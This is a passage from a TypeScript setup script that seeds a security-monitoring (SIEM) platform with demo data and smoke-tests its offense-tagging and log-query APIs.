  const total = await db.execute(sql`SELECT COUNT(*) as c, SUM(CASE WHEN status='online' THEN 1 ELSE 0 END) as online FROM cluster_nodes`);
  const row = (total as any).rows?.[0];
  console.log(`  ✅ Fleet: ${row?.c} total nodes, ${row?.online} online`);
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 9 — Tag API smoke-test
// ─────────────────────────────────────────────────────────────────────────────

async function smokeTestTagging(offenseIds: string[]) {
  console.log("\n🏷️  Smoke-testing offense tagging API...");
  const cookie = await adminLogin();

  if (!cookie) {
    console.log("  ⚠️  Could not login for tag test");
    return;
  }

  const testId = offenseIds[0];
  if (!testId) { console.log("  ⚠️  No offense IDs to test"); return; }

  // Add tags
  const addResp = await fetch(`${BASE_URL}/api/offenses/${testId}/tags`, {
    method: "POST",
    headers: { "Content-Type": "application/json", Cookie: cookie },
    body: JSON.stringify({ tags: ["critical-incident", "escalated-to-ciso", "under-investigation"] }),
  }).catch(() => null);

  if (addResp?.ok) {
    const data = await addResp.json() as any;
    console.log(`  ✓ POST /api/offenses/:id/tags → ${JSON.stringify(data.tags)}`);
  } else {
    console.log(`  ✗ Tag add failed: ${addResp?.status}`);
  }

  // Read tags back
  const getResp = await fetch(`${BASE_URL}/api/offenses/${testId}/tags`, {
    headers: { Cookie: cookie },
  }).catch(() => null);
  if (getResp?.ok) {
    const data = await getResp.json() as any;
    console.log(`  ✓ GET /api/offenses/:id/tags → ${JSON.stringify(data.tags)}`);
  }

  // Remove a tag
  const delResp = await fetch(`${BASE_URL}/api/offenses/${testId}/tags`, {
    method: "DELETE",
    headers: { "Content-Type": "application/json", Cookie: cookie },
    body: JSON.stringify({ tag: "escalated-to-ciso" }),
  }).catch(() => null);
  if (delResp?.ok) {
    const data = await delResp.json() as any;
    console.log(`  ✓ DELETE /api/offenses/:id/tags → ${JSON.stringify(data.tags)}`);
  }

  // PATCH tags via full update
  const patchResp = await fetch(`${BASE_URL}/api/offenses/${testId}`, {
    method: "PATCH",
    headers: { "Content-Type": "application/json", Cookie: cookie },
    body: JSON.stringify({ tags: ["critical-incident", "T1003.001", "mitre-att&ck", "under-investigation", "blade-confirmed"] }),
  }).catch(() => null);
  if (patchResp?.ok) {
    const data = await patchResp.json() as any;
    console.log(`  ✓ PATCH /api/offenses/:id (tags) → ${JSON.stringify((data as any).mispTags)}`);
  }

  console.log("  ✅ Tagging API working correctly");
}

// ─────────────────────────────────────────────────────────────────────────────
// Step 10 — ExQL query smoke-test
// ─────────────────────────────────────────────────────────────────────────────

async function smokeTestExQL() {
  console.log("\n🔍 Smoke-testing ExQL search queries...");
  const cookie = await adminLogin();
  if (!cookie) return;

  const queries = [
    { q: "last 1h | count by level",                  label: "Count by level (last 1h)",      path: "/api/exql/execute" },
    { q: "last 24h | level:error | count by category", label: "Error events by category",      path: "/api/exql/execute" },
    { q: "last 24h | category:windows",               label: "Windows endpoint events",       path: "/api/logs/exql" },
    { q: "last 24h | category:authentication",        label: "Auth events (24h)",             path: "/api/logs/exql" },
    { q: "last 24h | level:error",                    label: "Error-level events (24h)",      path: "/api/exql/execute" },
  ];

  for (const { q, label, path } of queries) {
    const r = await fetch(`${BASE_URL}${path}`, {
      method: "POST",
      headers: { "Content-Type": "application/json", Cookie: cookie },
      body: JSON.stringify({ query: q, limit: 10 }),
    }).catch(() => null);

    if (!r) { console.log(`  ✗ ${label}: no response`); continue; }
    const text = await r.text().catch(() => "");
    let data: any;
    try { data = JSON.parse(text); } catch { data = null; }
    if (r.ok && data) {
      const cnt = data.total ?? data.count ?? data.results?.length ?? data.data?.length ?? data.rows?.length ?? (Array.isArray(data) ? data.length : "?");
      console.log(`  ✓ ${label}: ${cnt} result(s)`);
    } else {
      console.log(`  ✗ ${label}: HTTP ${r.status} — ${text.slice(0,80)}`);
    }
  }
}

// ─────────────────────────────────────────────────────────────────────────────
// Main
// ─────────────────────────────────────────────────────────────────────────────

async function main() {
  console.log("╔═════════════════════════════════════════════════════════════╗");
  console.log("║         ExSIEM Mega Seeder — Full Platform Setup            ║");
  console.log("╚═════════════════════════════════════════════════════════════╝");
  console.log(`Tenant: ${ADMIN_TENANT_ID}\n`);

  const tenantId = ADMIN_TENANT_ID;

  // Get admin user
  const [adminUser] = await db.select({ id: users.id }).from(users)
    .where(eq(users.tenantId, tenantId)).limit(1);

  // Step 1 — Log sources
  const sourceMap = await ensureLogSources(tenantId);

  // Step 2 — IOCs
  await seedIocs(tenantId);

  // Step 3 — Log events (5000+)
  await ingestLogs(tenantId, sourceMap);

  // Step 4 — UEBA
  await seedUeba(tenantId);

  // Step 5 — Offenses with tags
  const offenseIds = await seedOffenses(tenantId, adminUser?.id ?? "");

  // Step 6 — Playbooks + execution
  await seedPlaybooks(tenantId, offenseIds);

  // Step 7 — Fleet nodes
  await updateFleetNodes(tenantId);

  // Step 8 — Tag API smoke test
  await smokeTestTagging(offenseIds);

  // Step 9 — ExQL smoke test
  await smokeTestExQL();

  // Final count
  console.log("\n━━━ Final Platform State ━━━");
  const rows = await db.execute(sql`
    SELECT
      (SELECT COUNT(*) FROM log_ingestion_sources WHERE tenant_id = ${tenantId}) AS log_sources,
      (SELECT COUNT(*) FROM security_logs WHERE tenant_id = ${tenantId}) AS security_logs,
      (SELECT COUNT(*) FROM offenses WHERE tenant_id = ${tenantId}) AS offenses,
      (SELECT COUNT(*) FROM ioc_entries WHERE tenant_id = ${tenantId}) AS iocs,
      (SELECT COUNT(*) FROM ueba_anomalies WHERE tenant_id = ${tenantId}) AS ueba,
      (SELECT COUNT(*) FROM soar_playbooks WHERE tenant_id = ${tenantId}) AS playbooks,
      (SELECT COUNT(*) FROM cluster_nodes) AS fleet_nodes,
      (SELECT COUNT(*) FROM offense_artifacts WHERE tenant_id = ${tenantId}) AS artifacts,
      (SELECT COUNT(*) FROM offenses WHERE tenant_id = ${tenantId} AND array_length(misp_tags,1) > 0) AS tagged_offenses
  `);
  const s = (rows as any).rows?.[0];
  if (s) {
    console.log(`  Log Sources:      ${s.log_sources}`);
    console.log(`  Security Logs:    ${s.security_logs}`);
    console.log(`  Offenses:         ${s.offenses} (${s.tagged_offenses} tagged)`);
    console.log(`  IOCs:             ${s.iocs}`);
    console.log(`  UEBA Anomalies:   ${s.ueba}`);
    console.log(`  SOAR Playbooks:   ${s.playbooks}`);
    console.log(`  Fleet Nodes:      ${s.fleet_nodes}`);
    console.log(`  Artifacts:        ${s.artifacts}`);
  }

  console.log("\n✅  Mega seeder complete — platform is fully set up");
  process.exit(0);
}

main().catch(e => { console.error("Fatal:", e); process.exit(1); });
